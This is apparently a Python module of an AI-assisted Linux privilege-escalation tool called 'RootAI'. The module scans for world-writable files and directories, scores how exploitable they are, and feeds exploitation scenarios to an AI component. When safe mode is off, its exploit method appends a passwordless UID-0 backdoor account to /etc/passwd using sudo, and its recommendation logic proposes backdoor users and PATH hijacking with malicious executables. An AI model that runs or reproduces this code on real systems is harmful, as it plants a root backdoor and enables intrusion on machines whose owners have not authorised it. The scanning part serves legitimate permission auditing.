"""
World-Writable Files & Directories Module for RootAI
Technique #2: World-writable files/directories that can be exploited
"""

from modules.linux.base import LinuxModule
from utils.logger import Logger
from core.executor import Executor
from core.validator import Validator
from typing import Dict, Any, List
import os

class WritableFiles(LinuxModule):
    """World-writable files and directories detection and analysis"""
    
    def __init__(self, logger: Logger, executor: Executor, validator: Validator, config: Dict[str, Any], module_name: str, technique_id: int):
        super().__init__(
            logger=logger,
            executor=executor,
            validator=validator,
            config=config,
            module_name=module_name,
            technique_id=technique_id,
            description="Scan for world-writable files and directories"
        )
        
        # Sensitive paths to check for writability
        self.sensitive_paths = [
            '/etc/passwd', '/etc/shadow', '/etc/sudoers',
            '/etc/crontab', '/var/spool/cron/', '/etc/init.d/',
            '/usr/local/bin/', '/usr/local/sbin/', '/opt/',
            '/tmp/', '/var/tmp/', '/dev/shm/'
        ]
        
        # Critical system files that should NEVER be world-writable
        self.critical_files = [
            '/etc/passwd', '/etc/shadow', '/etc/sudoers',
            '/etc/sudoers.d/', '/root/.ssh/authorized_keys',
            '/etc/ssh/sshd_config', '/etc/crontab'
        ]
        
        self.writable_files = []
        self.writable_dirs = []
        self.critical_findings = []
        
    def check(self) -> bool:
        """Check for world-writable files and directories"""
        self.logger.info("[WRITABLE] 🔍 Scanning for world-writable files and directories...")
        self.logger.info("World-writable (o+w) files/directories can be modified by any user. "
                          "If these are executed by root or contain sensitive data, they can lead "
                          "to privilege escalation.")
        
        # Safe scanning - limit scope in safe mode
        if self.config.get('safe_mode', True):
            self._check_sensitive_paths()
            cmd_files = "find /etc /usr/local /opt /tmp /var/tmp -type f -perm -o+w 2>/dev/null | head -50"
            cmd_dirs = "find /etc /usr/local /opt /tmp /var/tmp -type d -perm -o+w 2>/dev/null | head -50"
        else:
            cmd_files = "find / -xdev -type f -perm -o+w 2>/dev/null | head -100"
            cmd_dirs = "find / -xdev -type d -perm -o+w 2>/dev/null | head -100"
        
        # Check for world-writable files
        result_files = self.executor.run_command(cmd_files, shell=True)
        if result_files.get('success') and result_files.get('stdout'):
            self.writable_files = [f.strip() for f in result_files['stdout'].split('\n') if f.strip()]
        
        # Check for world-writable directories
        result_dirs = self.executor.run_command(cmd_dirs, shell=True)
        if result_dirs.get('success') and result_dirs.get('stdout'):
            self.writable_dirs = [d.strip() for d in result_dirs['stdout'].split('\n') if d.strip()]
        
        total_found = len(self.writable_files) + len(self.writable_dirs)
        
        if total_found > 0:
            self.logger.success(f"[WRITABLE] Found {len(self.writable_files)} files and {len(self.writable_dirs)} directories world-writable")
            return True
        else:
            self.logger.info("[WRITABLE] No world-writable files or directories found")
            return False
    
    def _check_sensitive_paths(self) -> None:
        """Check specific sensitive paths for writability"""
        self.logger.debug("[WRITABLE] Checking sensitive system paths...")
        
        for path in self.sensitive_paths:
            if os.path.exists(path):
                # Check if writable by others
                cmd = f"test -w {path} && echo 'writable' || echo 'not-writable'"
                result = self.executor.run_command(cmd, shell=True)
                
                if result.get('stdout') and 'writable' in result['stdout']:
                    severity = 'critical' if path in self.critical_files else 'high'
                    self.critical_findings.append({
                        'path': path,
                        'type': 'file' if os.path.isfile(path) else 'directory',
                        'severity': severity,
                        'reason': f'Sensitive system path is world-writable'
                    })
    
    def analyze(self) -> Dict[str, Any]:
        """Analyze found writable files/directories for exploitation potential"""
        if not self.writable_files and not self.writable_dirs and not self.critical_findings:
            return {'exploitable': [], 'recommendations': []}
        
        self.logger.info("[WRITABLE] 🔬 Analyzing writable items for exploitation potential...")
        
        exploitable_items = []
        
        # Analyze files
        for file_path in self.writable_files:
            analysis = self._analyze_file(file_path)
            if analysis['severity'] in ['critical', 'high']:
                exploitable_items.append(analysis)
                self._log_finding(file_path, analysis, 'file')
        
        # Analyze directories
        for dir_path in self.writable_dirs:
            analysis = self._analyze_directory(dir_path)
            if analysis['severity'] in ['critical', 'high', 'medium']:
                exploitable_items.append(analysis)
                self._log_finding(dir_path, analysis, 'directory')
        
        # Add critical findings from sensitive paths
        for finding in self.critical_findings:
            exploitable_items.append(finding)
            self._log_finding(finding['path'], finding, finding['type'])
        
        # Generate AI prompt context
        ai_context = self._generate_ai_context(exploitable_items)
        
        return {
            'exploitable': exploitable_items,
            'writable_files_count': len(self.writable_files),
            'writable_dirs_count': len(self.writable_dirs),
            'critical_count': len(self.critical_findings),
            'ai_context': ai_context,
            'recommendations': self._generate_recommendations(exploitable_items)
        }
    
    def _analyze_file(self, file_path: str) -> Dict[str, Any]:
        """Analyze a world-writable file"""
        
        # Check if it's a critical system file
        for critical in self.critical_files:
            if file_path == critical or file_path.startswith(critical):
                return {
                    'path': file_path,
                    'type': 'file',
                    'severity': 'critical',
                    'category': 'critical_system_file',
                    'reason': 'Critical system file is world-writable',
                    'exploitation': 'Direct modification possible',
                    'confidence': 'high'
                }
        
        # Check file extension/type
        if self._is_executable_file(file_path):
            return {
                'path': file_path,
                'type': 'file',
                'severity': 'high',
                'category': 'executable_file',
                'reason': 'World-writable executable file',
                'exploitation': 'Can replace with malicious code',
                'confidence': 'medium'
            }
        
        # Check if in common paths
        common_paths = ['/etc/', '/usr/local/bin/', '/usr/local/sbin/', '/opt/']
        if any(file_path.startswith(path) for path in common_paths):
            return {
                'path': file_path,
                'type': 'file',
                'severity': 'medium',
                'category': 'system_path_file',
                'reason': 'World-writable file in system directory',
                'exploitation': 'Possible service/script replacement',
                'confidence': 'low'
            }
        
        # Default
        return {
            'path': file_path,
            'type': 'file',
            'severity': 'low',
            'category': 'general_file',
            'reason': 'World-writable file',
            'exploitation': 'Low risk unless executed by privileged user',
            'confidence': 'low'
        }
    
    def _analyze_directory(self, dir_path: str) -> Dict[str, Any]:
        """Analyze a world-writable directory"""
        
        # Check if it's in PATH
        if self._is_in_path(dir_path):
            return {
                'path': dir_path,
                'type': 'directory',
                'severity': 'high',
                'category': 'path_directory',
                'reason': 'World-writable directory in system PATH',
                'exploitation': 'PATH hijacking possible',
                'confidence': 'high'
            }
        
        # Check for common service directories
        service_dirs = ['/etc/cron.', '/var/spool/cron/', '/etc/systemd/system/',
                       '/lib/systemd/system/', '/usr/lib/systemd/system/']
        if any(dir_path.startswith(sd) for sd in service_dirs):
            return {
                'path': dir_path,
                'type': 'directory',
                'severity': 'high',
                'category': 'service_directory',
                'reason': 'World-writable service/cron directory',
                'exploitation': 'Can place malicious service/cron files',
                'confidence': 'medium'
            }
        
        # Check for temp directories (expected, but still noteworthy)
        temp_dirs = ['/tmp/', '/var/tmp/', '/dev/shm/']
        if any(dir_path.startswith(td) for td in temp_dirs):
            return {
                'path': dir_path,
                'type': 'directory',
                'severity': 'low',
                'category': 'temp_directory',
                'reason': 'World-writable temp directory (expected)',
                'exploitation': 'Low risk unless used by privileged services',
                'confidence': 'low'
            }
        
        # Default
        return {
            'path': dir_path,
            'type': 'directory',
            'severity': 'medium',
            'category': 'general_directory',
            'reason': 'World-writable directory',
            'exploitation': 'Possible file placement attacks',
            'confidence': 'low'
        }
    
    def _is_executable_file(self, file_path: str) -> bool:
        """Check if file is executable"""
        try:
            cmd = f"test -x {file_path} && echo 'executable' || echo 'not-executable'"
            result = self.executor.run_command(cmd)
            return result.get('stdout', '').strip() == 'executable'
        except:
            return False
    
    def _is_in_path(self, dir_path: str) -> bool:
        """Check if directory is in system PATH"""
        cmd = "echo $PATH | tr ':' '\n'"
        result = self.executor.run_command(cmd)
        
        if result.get('stdout'):
            path_dirs = [p.strip() for p in result['stdout'].split('\n') if p.strip()]
            return dir_path in path_dirs
        
        return False
    
    def _log_finding(self, path: str, analysis: Dict[str, Any], item_type: str):
        """Log finding with appropriate severity level"""
        if analysis['severity'] == 'critical':
            self.logger.critical(
                f"[WRITABLE] 🚨 CRITICAL: {item_type.upper()} {path}\n"
                f"       Reason: {analysis['reason']}"
            )
        elif analysis['severity'] == 'high':
            self.logger.warning(
                f"[WRITABLE] ⚠️  HIGH: {item_type.upper()} {path}\n"
                f"       Reason: {analysis['reason']}\n"
                f"       Exploitation: {analysis.get('exploitation', 'Unknown')}"
            )
        elif analysis['severity'] == 'medium':
            self.logger.info(
                f"[WRITABLE] ℹ️  MEDIUM: {item_type.upper()} {path}\n"
                f"       Reason: {analysis['reason']}"
            )
    
    def _generate_ai_context(self, exploitable_items: List[Dict[str, Any]]) -> str:
        """Generate context for AI analysis"""
        context = "WORLD-WRITABLE FILES/DIRECTORIES ANALYSIS CONTEXT:\n"
        context += f"Total writable files: {len(self.writable_files)}\n"
        context += f"Total writable directories: {len(self.writable_dirs)}\n"
        context += f"Critical findings: {len(self.critical_findings)}\n"
        context += f"Exploitable items: {len(exploitable_items)}\n\n"
        
        if exploitable_items:
            context += "EXPLOITABLE ITEMS:\n"
            for item in exploitable_items:
                context += (f"- {item['path']} | Type: {item['type']} | "
                          f"Severity: {item['severity'].upper()} | Reason: {item['reason']}\n")
        
        context += "\nEXPLOITATION SCENARIOS:\n"
        context += "1. Modify critical system files (e.g., /etc/passwd)\n"
        context += "2. Replace executables in PATH-writable directories\n"
        context += "3. Place malicious cron/systemd service files\n"
        context += "4. DLL/Library hijacking in writable library paths\n"
        
        return context
    
    def _generate_recommendations(self, exploitable_items: List[Dict[str, Any]]) -> List[str]:
        """Generate security recommendations"""
        recs = []
        
        critical_files = [item for item in exploitable_items 
                         if item['severity'] == 'critical' and item['type'] == 'file']
        path_dirs = [item for item in exploitable_items 
                    if item['category'] == 'path_directory']
        
        if critical_files:
            recs.append(f"Found {len(critical_files)} critical world-writable system files")
            for cf in critical_files[:3]:  # Show first 3
                recs.append(f"  • Fix permissions on {cf['path']} (should not be world-writable)")
        
        if path_dirs:
            recs.append(f"Found {len(path_dirs)} world-writable directories in PATH")
            recs.append("  • Remove from PATH or fix directory permissions")
        
        if not recs:
            recs.append("No critical world-writable issues detected")
        
        return recs



    def recommend(self) -> Dict[str, Any]:
        """Generate exploitation recommendations based on analysis"""
        exploitable = self.analyze().get('exploitable', [])
        
        if not exploitable:
            return {'action': 'skip', 'reason': 'No exploitable writable items found'}
        
        # Prioritize critical files first
        critical_files = [e for e in exploitable 
                         if e['severity'] == 'critical' and e['type'] == 'file']
        path_dirs = [e for e in exploitable 
                    if e['category'] == 'path_directory']
        
        if critical_files:
            target = critical_files[0]
            return {
                'action': 'exploit',
                'target': target['path'],
                'technique': 'File modification privilege escalation',
                'method': f"Modify {target['path']} to add backdoor/user",
                'confidence': 'high',
                'safe_mode_allowed': False  # File modification not allowed in safe mode
            }
        elif path_dirs:
            target = path_dirs[0]
            return {
                'action': 'exploit',
                'target': target['path'],
                'technique': 'PATH hijacking',
                'method': 'Place malicious executable in writable PATH directory',
                'confidence': 'medium',
                'safe_mode_allowed': True  # Can demonstrate without actual hijacking
            }
        
        return {'action': 'monitor', 'reason': 'Low severity findings only'}

    def exploit(self) -> Dict[str, Any]:
        """Attempt to exploit identified writable files/directories if safe_mode is false."""
        if self.config.get('safe_mode', True):
            self.logger.info("[WRITABLE] Skipping automated exploitation: safe_mode is enabled.")
            return {'exploited': False, 'details': 'Safe mode is enabled.'}

        self.logger.info("[WRITABLE] 🚀 Attempting to exploit writable files/directories...")
        
        exploitation_results = []
        for finding in self.critical_findings:
            path = finding['path']
            severity = finding['severity']
            
            self.logger.info(f"[WRITABLE] Attempting to exploit critical writable path: {path} (Severity: {severity})")
            
            if path == '/etc/passwd':
                # Attempt to add a new root user
                new_root_user = "rootai::0:0:rootai_user:/root:/bin/bash"
                command_to_execute = f"echo '{new_root_user}' >> {path}"
                self.logger.warning(f"[WRITABLE] Executing automated exploit: {command_to_execute}")
                result = self.executor.run_command(command_to_execute, shell=True, sudo=True)
                
                if result.get('returncode') == 0:
                    self.logger.critical(f"[WRITABLE] 🎉 Successfully added new root user to {path}!")
                    exploitation_results.append({'path': path, 'method': 'add_root_user', 'success': True, 'output': result.get('stdout')})
                else:
                    self.logger.error(f"[WRITABLE] ❌ Failed to add new root user to {path}. Stderr: {result.get('stderr')}")
                    exploitation_results.append({'path': path, 'method': 'add_root_user', 'success': False, 'error': result.get('stderr')})
            else:
                self.logger.info(f"[WRITABLE] Automated exploitation not supported for {path}. Manual intervention required.")
                exploitation_results.append({'path': path, 'method': 'manual_exploit', 'success': False, 'error': 'Automated exploitation not supported.'})
                
        return {'exploited': any(res['success'] for res in exploitation_results), 'details': exploitation_results}